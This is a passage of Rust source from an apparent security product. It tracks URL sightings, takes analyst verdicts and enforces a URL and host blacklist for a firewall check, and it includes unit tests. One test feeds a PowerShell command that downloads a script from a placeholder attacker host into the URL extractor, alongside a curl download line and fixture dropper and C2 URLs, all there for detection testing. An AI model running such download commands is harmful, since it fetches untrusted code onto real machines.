            .filter(|t| !t.is_empty())
            .map(str::to_string)
    });
    let rich_reason = json_opt_str(details, &["reason", "description"])
        .unwrap_or_else(|| reason.trim().to_string());
    if url_detections.is_empty() {
        if let Some(ref title) = rule_title {
            url_detections.push(UrlDetectionDetail {
                rule_id: source.to_string(),
                title: title.clone(),
                severity: verdict.to_ascii_lowercase(),
                score,
                details: rich_reason.clone(),
            });
        }
    }

    let eff_sha = json_opt_str(details, &["payload_sha256", "sha256"]).or_else(|| {
        sha256
            .map(str::trim)
            .filter(|s| s.len() == 64)
            .map(str::to_ascii_lowercase)
    });
    let eff_file = json_opt_str(details, &["file_name"]).or_else(|| {
        file_name
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string)
    });
    let eff_score = json_opt_u64(details, &["score"])
        .map(|n| n.min(100) as u32)
        .filter(|&n| n > 0)
        .unwrap_or(score);

    record_detailed(UrlSighting {
        url,
        host: json_opt_str(details, &["domain", "hostname"]).unwrap_or(parsed.host),
        scheme: json_opt_str(details, &["scheme"]).unwrap_or(parsed.scheme),
        port: json_opt_u64(details, &["port", "remote_port"])
            .and_then(|n| u16::try_from(n).ok())
            .or(parsed.port),
        path: json_opt_str(details, &["path"]).unwrap_or(parsed.path),
        query: parsed.query,
        is_ip: Some(parsed.is_ip),
        verdict: json_opt_str(details, &["verdict"]).unwrap_or_else(|| verdict.to_string()),
        threat: threat
            .map(str::trim)
            .filter(|t| !t.is_empty())
            .map(str::to_string)
            .or(rule_title),
        reason: rich_reason,
        score: eff_score,
        liveness: "ACTIVE".to_string(),
        source: source.to_string(),
        machine_id: machine_id.trim().to_string(),
        http_method: json_opt_str(details, &["http_method"]),
        http_status: json_opt_u64(details, &["status", "http_status"])
            .and_then(|n| u16::try_from(n).ok()),
        content_type: json_opt_str(details, &["content_type"]),
        content_disposition: json_opt_str(details, &["content_disposition"]),
        content_length: json_opt_u64(details, &["content_length"]),
        referer: json_opt_str(details, &["referer"]),
        user_agent: json_opt_str(details, &["user_agent"]),
        redirect_location: json_opt_str(details, &["redirect_location"]),
        remote_ip: json_opt_str(details, &["remote_ip", "dst_ip"]),
        action_taken: json_opt_str(details, &["action"]),
        file_name: eff_file.or(parsed.file_name),
        file_extension: parsed.file_extension,
        payload_sha256: eff_sha,
        payload_size: json_opt_u64(details, &["payload_size", "size"]),
        payload_magic: json_opt_str(details, &["payload_magic"]),
        payload_verdict: json_opt_str(details, &["payload_verdict", "verdict"]),
        payload_threat: json_opt_str(details, &["payload_threat"])
            .or_else(|| threat.map(str::to_string)),
        payload_detections,
        process_name: json_opt_str(details, &["process_name"]).or_else(|| {
            process_name
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string)
        }),
        exe_path: json_opt_str(details, &["exe_path"]).or_else(|| {
            exe_path
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string)
        }),
        pid: json_opt_u64(details, &["pid"])
            .and_then(|n| u32::try_from(n).ok())
            .or(pid.filter(|&p| p > 0)),
        detections: url_detections,
        ..Default::default()
    });
}

fn append(entry: &UrlInsight) {
    let Ok(line) = serde_json::to_string(entry) else {
        return;
    };
    let guard = db().lock().unwrap_or_else(|e| e.into_inner());
    if let Some(conn) = guard.as_ref() {
        if let Ok(mut st) = conn.prepare_cached(
            "INSERT INTO urls (url, data) VALUES (?1, ?2)
             ON CONFLICT(url) DO UPDATE SET data = excluded.data",
        ) {
            let _ = st.execute(params![entry.url, line]);
        }
    }
}

/// Analyst verdict for a listed URL; an empty `verdict` removes the review (the engine
/// verdict applies again).
#[cfg(test)]
pub fn review(
    url: &str,
    verdict: &str,
    threat: Option<&str>,
    note: &str,
    analyst: &str,
) -> Result<UrlInsight, String> {
    review_with_scope(url, verdict, threat, note, analyst, None, false)
}

/// Analyst verdict + optional enforcement scope (`"url"` or `"host"`), optionally creating
/// the entry when manually blacklisting an unseen URL.
pub fn review_with_scope(
    url: &str,
    verdict: &str,
    threat: Option<&str>,
    note: &str,
    analyst: &str,
    block_scope: Option<&str>,
    create_if_missing: bool,
) -> Result<UrlInsight, String> {
    let url_trimmed = url.trim();
    if url_trimmed.is_empty() {
        return Err("URL cannot be empty".into());
    }
    let verdict = verdict.trim().to_ascii_lowercase();
    if !verdict.is_empty() && !crate::human_review::VERDICTS.contains(&verdict.as_str()) {
        return Err("verdict must be malicious, suspicious or clean".into());
    }
    let scope = match block_scope.map(str::trim).filter(|s| !s.is_empty()) {
        None => None,
        Some(s) if s.eq_ignore_ascii_case("url") => Some("url".to_string()),
        Some(s) if s.eq_ignore_ascii_case("host") => Some("host".to_string()),
        Some(_) => return Err("block_scope must be url or host".into()),
    };

    let entry = {
        let mut m = map().write().unwrap();
        if !m.contains_key(url_trimmed) {
            if !create_if_missing {
                return Err("URL is not in the list".into());
            }
            if verdict.is_empty() {
                return Err("a verdict is required when adding a new URL".into());
            }
            let lower = url_trimmed.to_ascii_lowercase();
            if !lower.starts_with("http://") && !lower.starts_with("https://") {
                return Err("URL must start with http:// or https://".into());
            }
            let parsed = parse_url_parts(url_trimmed);
            if parsed.host.is_empty() {
                return Err("URL must include a valid host".into());
            }
            let now = chrono::Utc::now().to_rfc3339();
            m.insert(
                url_trimmed.to_string(),
                UrlInsight {
                    url: url_trimmed.to_string(),
                    host: parsed.host,
                    scheme: parsed.scheme,
                    port: parsed.port,
                    path: parsed.path,
                    query: parsed.query,
                    is_ip: Some(parsed.is_ip),
                    file_name: parsed.file_name,
                    file_extension: parsed.file_extension,
                    verdict: verdict.clone(),
                    threat: threat
                        .map(str::trim)
                        .filter(|t| !t.is_empty() && verdict != "clean")
                        .map(str::to_string),
                    reason: if note.trim().is_empty() {
                        "Manually added by analyst".to_string()
                    } else {
                        note.trim().to_string()
                    },
                    score: match verdict.as_str() {
                        "malicious" => 100,
                        "suspicious" => 60,
                        _ => 0,
                    },
                    liveness: "MANUAL".to_string(),
                    first_seen: now.clone(),
                    last_seen: now,
                    seen_count: 1,
                    sources: vec!["manual_blacklist".to_string()],
                    ..Default::default()
                },
            );
        }
        let e = m.get_mut(url_trimmed).ok_or("URL is not in the list")?;
        if verdict.is_empty() {
            e.human_verdict = None;
            e.human_threat = None;
            e.human_note.clear();
            e.analyst.clear();
            e.reviewed_at = None;
            e.block_scope.clear();
        } else {
            e.human_threat = threat
                .map(str::trim)
                .filter(|t| !t.is_empty() && verdict != "clean")
                .map(str::to_string);
            e.human_verdict = Some(verdict);
            e.human_note = note.trim().to_string();
            e.analyst = analyst.trim().to_string();
            e.reviewed_at = Some(chrono::Utc::now().to_rfc3339());
            if let Some(sc) = scope {
                e.block_scope = sc;
            } else if e.block_scope.is_empty() {
                e.block_scope = "url".to_string();
            }
        }
        e.clone()
    };
    refresh_blacklist_index();
    if !cfg!(test) && !crate::config::is_archive() {
        append(&entry);
    }
    Ok(entry)
}

/// (verdict, threat, note) an analyst gave `url`, if any.
pub fn human(url: &str) -> Option<(String, Option<String>, String)> {
    let m = map().read().unwrap();
    let e = m.get(url)?;
    Some((
        e.human_verdict.clone()?,
        e.human_threat.clone(),
        e.human_note.clone(),
    ))
}

/// Checks exact URL, canonical normalized URL, and any host-scoped malicious blacklist entry.
pub fn human_for_url(url: &str, host: &str) -> Option<(String, Option<String>, String)> {
    if let Some(exact) = human(url) {
        return Some(exact);
    }
    let norm = normalize_url_key(url);
    {
        let m = map().read().unwrap();
        for e in m.values() {
            if let Some(ref hv) = e.human_verdict {
                if normalize_url_key(&e.url) == norm {
                    return Some((hv.clone(), e.human_threat.clone(), e.human_note.clone()));
                }
            }
        }
    }
    let host_clean = strip_host_port(host).0;
    if !host_clean.is_empty() {
        let idx = blacklist_index().read().unwrap();
        if let Some(hit) = idx.hosts.get(&host_clean) {
            return Some((
                "malicious".to_string(),
                Some(hit.threat.clone()),
                if hit.note.is_empty() {
                    format!("Host blacklisted by analyst ({})", hit.host)
                } else {
                    hit.note.clone()
                },
            ));
        }
    }
    None
}

fn match_blacklist_in_index(
    idx: &BlacklistIndex,
    req: &crate::firewall_rules::FirewallCheckRequest,
) -> Option<crate::firewall_rules::FirewallCheckResult> {
    if idx.urls.is_empty() && idx.hosts.is_empty() {
        return None;
    }

    let candidate_url: Option<String> = req
        .url
        .as_deref()
        .map(str::trim)
        .filter(|u| !u.is_empty())
        .map(str::to_string)
        .or_else(|| {
            let dom = req.domain.as_deref()?.trim();
            let path = req.http_path.as_deref()?.trim();
            if dom.is_empty() || path.is_empty() {
                return None;
            }
            let scheme = if req.protocol.eq_ignore_ascii_case("http") || req.dst_port == 80 {
                "http"
            } else {
                "https"
            };
            Some(format!("{scheme}://{dom}{path}"))
        });

    if let Some(ref url) = candidate_url {
        let norm = normalize_url_key(url);
        if let Some(hit) = idx.urls.get(&norm) {
            return Some(crate::firewall_rules::FirewallCheckResult {
                matched: true,
                rule_name: format!("URL.AnalystBlacklist: {}", hit.threat),
                action: "block".to_string(),
                description: if hit.note.is_empty() {
                    format!("Analyst blacklisted URL: {}", hit.url)
                } else {
                    format!("Analyst blacklisted URL ({}): {}", hit.note, hit.url)
                },
                severity: Some("high".to_string()),
                change_request_body: None,
                change_response_body: None,
            });
        }
    }

    let host_key = req
        .domain
        .as_deref()
        .map(|d| strip_host_port(d).0)
        .filter(|h| !h.is_empty())
        .or_else(|| {
            candidate_url
                .as_deref()
                .map(parse_url_parts)
                .map(|p| p.host)
                .filter(|h| !h.is_empty())
        });

    if let Some(h) = host_key {
        if let Some(hit) = idx.hosts.get(&h) {
            return Some(crate::firewall_rules::FirewallCheckResult {
                matched: true,
                rule_name: format!("URL.AnalystHostBlacklist: {}", hit.threat),
                action: "block".to_string(),
                description: if hit.note.is_empty() {
                    format!("Analyst blacklisted host: {}", hit.host)
                } else {
                    format!("Analyst blacklisted host ({}): {}", hit.note, hit.host)
                },
                severity: Some("high".to_string()),
                change_request_body: None,
                change_response_body: None,
            });
        }
    }

    None
}

/// Evaluates an incoming firewall/proxy check against analyst-blacklisted URLs and hosts.
pub fn match_firewall_blacklist(
    req: &crate::firewall_rules::FirewallCheckRequest,
) -> Option<crate::firewall_rules::FirewallCheckResult> {
    let idx = blacklist_index().read().unwrap();
    match_blacklist_in_index(&idx, req)
}

/// Returns all hosts associated with analyst-blacklisted URLs so the client TLS proxy
/// inspects traffic to them even when only an exact path URL was blacklisted.
pub fn blacklisted_hosts() -> Vec<String> {
    let idx = blacklist_index().read().unwrap();
    let mut hosts: Vec<String> = idx.monitored_hosts.iter().cloned().collect();
    hosts.sort();
    hosts
}

/// Counts per (human first) verdict and the URLs matching `query` (URL, host, threat,
/// file name, SHA-256, process, source, machine, referer, remote IP, or rule title) and
/// `verdict` ("" or "all" = all verdicts, "threat" = malicious + suspicious, "unreviewed" =
/// threats no analyst has answered, "reviewed", "clean"/"benign", "unknown", or one verdict),
/// most recently seen first, at most `limit`.
pub fn list(query: &str, verdict: &str, limit: usize) -> serde_json::Value {
    let m = map().read().unwrap();
    let mut counts: std::collections::BTreeMap<&str, usize> = std::collections::BTreeMap::new();
    let mut reviewed = 0;
    for i in m.values() {
        *counts.entry(i.effective()).or_default() += 1;
        reviewed += i.human_verdict.is_some() as usize;
    }
    let q = query.trim().to_lowercase();
    let mut items: Vec<&UrlInsight> = m
        .values()
        .filter(|i| match verdict {
            "" | "all" => true,
            "threat" => is_threat(i.effective()),
            "unreviewed" => is_threat(&i.verdict) && i.human_verdict.is_none(),
            "reviewed" => i.human_verdict.is_some(),
            "clean" | "benign" => i.effective() == "clean",
            "unknown" => i.effective() == "unknown",
            v => i.effective() == v,
        })
        .filter(|i| {
            q.is_empty()
                || i.url.to_lowercase().contains(&q)
                || i.host.to_lowercase().contains(&q)
                || i.threat
                    .as_deref()
                    .is_some_and(|t| t.to_lowercase().contains(&q))
                || i.human_threat
                    .as_deref()
                    .is_some_and(|t| t.to_lowercase().contains(&q))
                || i.file_name
                    .as_deref()
                    .is_some_and(|f| f.to_lowercase().contains(&q))
                || i.payload_sha256
                    .as_deref()
                    .is_some_and(|h| h.to_lowercase().contains(&q))
                || i.process_name
                    .as_deref()
                    .is_some_and(|p| p.to_lowercase().contains(&q))
                || i.referer
                    .as_deref()
                    .is_some_and(|r| r.to_lowercase().contains(&q))
                || i.remote_ip
                    .as_deref()
                    .is_some_and(|ip| ip.to_lowercase().contains(&q))
                || i.sources.iter().any(|s| s.to_lowercase().contains(&q))
                || i.machine_ids
                    .iter()
                    .any(|id| id.to_lowercase().contains(&q))
                || i.detections.iter().any(|d| {
                    d.title.to_lowercase().contains(&q) || d.rule_id.to_lowercase().contains(&q)
                })
        })
        .collect();
    let matched = items.len();
    items.sort_by(|a, b| b.last_seen.cmp(&a.last_seen));
    items.truncate(limit);
    serde_json::json!({
        "ok": true,
        "total": m.len(),
        "counts": counts,
        "reviewed": reviewed,
        "matched": matched,
        "items": items,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn analyst_verdict_wins_and_can_be_removed() {
        let url = "https://phish.example/login";
        map().write().unwrap().insert(
            url.to_string(),
            UrlInsight {
                url: url.to_string(),
                host: "phish.example".into(),
                verdict: "malicious".into(),
                threat: Some("Phishing".into()),
                reason: String::new(),
                score: 90,
                liveness: "ACTIVE".into(),
                first_seen: "2026-10-27T00:00:00Z".into(),
                last_seen: "2026-10-27T00:00:00Z".into(),
                seen_count: 1,
                ..Default::default()
            },
        );
        assert_eq!(list("", "unreviewed", 10)["matched"], 1);
        assert!(review(url, "pua", None, "", "").is_err());
        assert!(review("https://not-listed.example/", "clean", None, "", "").is_err());

        let e = review(
            url,
            "Clean",
            Some("ignored for clean"),
            "bank's own login page",
            "ana",
        )
        .unwrap();
        assert_eq!((e.effective(), e.human_threat.as_deref()), ("clean", None));
        assert_eq!(human(url).unwrap().0, "clean");
        let l = list("", "all", 10);
        assert_eq!(
            (l["counts"]["clean"].as_u64(), l["reviewed"].as_u64()),
            (Some(1), Some(1))
        );
        assert_eq!(
            list("", "threat", 10)["matched"],
            0,
            "no longer counted as a threat"
        );

        let e = review(url, "", None, "", "").unwrap();
        assert_eq!(e.effective(), "malicious", "engine verdict applies again");
        assert!(human(url).is_none());

        // Blacklisting as malicious updates the live firewall blacklist index too.
        let bl = review_with_scope(
            url,
            "malicious",
            Some("Phishing.Web.CredentialHarvest"),
            "confirmed phishing",
            "ana",
            Some("url"),
            false,
        )
        .unwrap();
        assert_eq!(bl.block_scope, "url");
        assert!(blacklisted_hosts().iter().any(|h| h == "phish.example"));
        let fw_hit = match_firewall_blacklist(&crate::firewall_rules::FirewallCheckRequest {
            url: Some("https://PHISH.EXAMPLE:443/login#frag".to_string()),
            domain: Some("phish.example".to_string()),
            ..Default::default()
        })
        .expect("exact URL blacklist must match");
        assert!(fw_hit.matched);
        assert_eq!(fw_hit.action, "block");
        let other_path = match_firewall_blacklist(&crate::firewall_rules::FirewallCheckRequest {
            url: Some("https://phish.example/about".to_string()),
            domain: Some("phish.example".to_string()),
            ..Default::default()
        });
        assert!(
            other_path.is_none(),
            "url-scoped rule must not block unrelated paths"
        );
        let _ = review(url, "", None, "", "");
    }

    #[test]
    fn download_report_sighting_links_url_to_payload() {
        let sha = "ab".repeat(32);
        let page = "https://files.example/download";
        let s = download_report_sighting(
            "https://cdn.example/payload.exe",
            Some(page),
            &sha,
            "payload.exe",
            "malicious",
        )
        .expect("malicious download report must be accepted");
        assert_eq!(s.source, "multron_download_manager");
        assert_eq!(s.verdict, "malicious");
        assert_eq!(s.payload_sha256.as_deref(), Some(sha.as_str()));
        assert_eq!(s.file_name.as_deref(), Some("payload.exe"));
        assert_eq!(s.referer.as_deref(), Some(page));
        assert!(
            s.detections
                .iter()
                .any(|d| d.rule_id == "multron_download_manager")
        );
        let mut entry = UrlInsight {
            url: s.url.clone(),
            host: "cdn.example".into(),
            ..Default::default()
        };
        merge_sighting_into(&mut entry, s, "2026-12-18T00:00:00Z".into());
        assert_eq!(entry.payload_sha256.as_deref(), Some(sha.as_str()));
        assert_eq!(entry.file_name.as_deref(), Some("payload.exe"));
        assert_eq!(entry.referer.as_deref(), Some(page));
        assert_eq!(entry.verdict, "malicious");
        assert!(
            entry
                .sources
                .iter()
                .any(|src| src == "multron_download_manager")
        );

        // Only threats on external http(s) URLs are recorded.
        assert!(
            download_report_sighting("https://x.example/a.exe", None, &sha, "a.exe", "clean")
                .is_none()
        );
        assert!(
            download_report_sighting("ftp://x.example/a.exe", None, &sha, "a.exe", "malicious")
                .is_none()
        );
        assert!(
            download_report_sighting("http://127.0.0.1/a.exe", None, &sha, "a.exe", "malicious")
                .is_none()
        );
        assert!(
            download_report_sighting("http://localhost/a.exe", None, &sha, "a.exe", "malicious")
                .is_none()
        );
        let suspicious =
            download_report_sighting("https://x.example/a.exe", None, &sha, "a.exe", "suspicious")
                .unwrap();
        assert_eq!(suspicious.verdict, "suspicious");
        assert!(suspicious.payload_detections[0].contains("Suspicious"));
    }

    #[test]
    fn extract_http_url_finds_url_inside_command_line() {
        assert_eq!(
            extract_http_url(r#"powershell -c "iwr https://evil.example/a.ps1 -OutFile c:\a.ps1""#),
            Some("https://evil.example/a.ps1")
        );
        assert_eq!(
            extract_http_url("curl http://x.example/dl.exe,next"),
            Some("http://x.example/dl.exe")
        );
        assert_eq!(extract_http_url("not a url at all"), None);
        assert_eq!(extract_http_url("http://"), None);
        assert_eq!(
            extract_http_url("open (https://example.org/page#frag)"),
            Some("https://example.org/page#frag")
        );
        assert!(is_http_url("https://example.org/"));
        assert!(!is_http_url("example.org"));
        assert!(!is_http_url("ééééééééé"));
    }

    #[test]
    fn parse_url_parts_and_normalize_key() {
        let p = parse_url_parts("HTTPS://Evil.Example:443/dl/Dropper.EXE?v=1#top");
        assert_eq!(p.scheme, "https");
        assert_eq!(p.host, "evil.example");
        assert_eq!(p.port, Some(443));
        assert_eq!(p.path, "/dl/Dropper.EXE");
        assert_eq!(p.query, "v=1");
        assert!(!p.is_ip);
        assert_eq!(p.file_name.as_deref(), Some("Dropper.EXE"));
        assert_eq!(p.file_extension.as_deref(), Some(".exe"));
        assert_eq!(
            normalize_url_key("HTTPS://Evil.Example:443/dl/Dropper.EXE?v=1#top"),
            "https://evil.example/dl/Dropper.EXE?v=1"
        );
    }

    #[test]
    fn blacklist_index_respects_url_vs_host_scope() {
        let url_entry = UrlInsight {
            url: "https://github.com/bad/repo/releases/download/v1/payload.exe".into(),
            host: "github.com".into(),
            verdict: "malicious".into(),
            human_verdict: Some("malicious".into()),
            human_threat: Some("Trojan.Win32.Dropper".into()),
            block_scope: "url".into(),
            ..Default::default()
        };
        let host_entry = UrlInsight {
            url: "http://c2.bad.example/gate.php".into(),
            host: "c2.bad.example".into(),
            verdict: "malicious".into(),
            human_verdict: Some("malicious".into()),
            human_threat: Some("C2.Server".into()),
            block_scope: "host".into(),
            ..Default::default()
        };
        let idx = build_blacklist_index(&[url_entry, host_entry]);
        assert!(idx.monitored_hosts.contains("github.com"));
        assert!(idx.monitored_hosts.contains("c2.bad.example"));

        let github_other = crate::firewall_rules::FirewallCheckRequest {
            url: Some("https://github.com/good/repo".into()),
            domain: Some("github.com".into()),
            ..Default::default()
        };
        assert!(match_blacklist_in_index(&idx, &github_other).is_none());

        let github_bad = crate::firewall_rules::FirewallCheckRequest {
            url: Some("https://github.com/bad/repo/releases/download/v1/payload.exe".into()),
            domain: Some("github.com".into()),
            ..Default::default()
        };
        assert_eq!(
            match_blacklist_in_index(&idx, &github_bad).map(|r| r.action),
            Some("block".into())
        );

        let c2_any_path = crate::firewall_rules::FirewallCheckRequest {
            url: Some("https://c2.bad.example/other/stage2.bin".into()),
            domain: Some("c2.bad.example".into()),
            ..Default::default()
        };
        assert_eq!(
            match_blacklist_in_index(&idx, &c2_any_path).map(|r| r.action),
            Some("block".into())
        );
    }
}
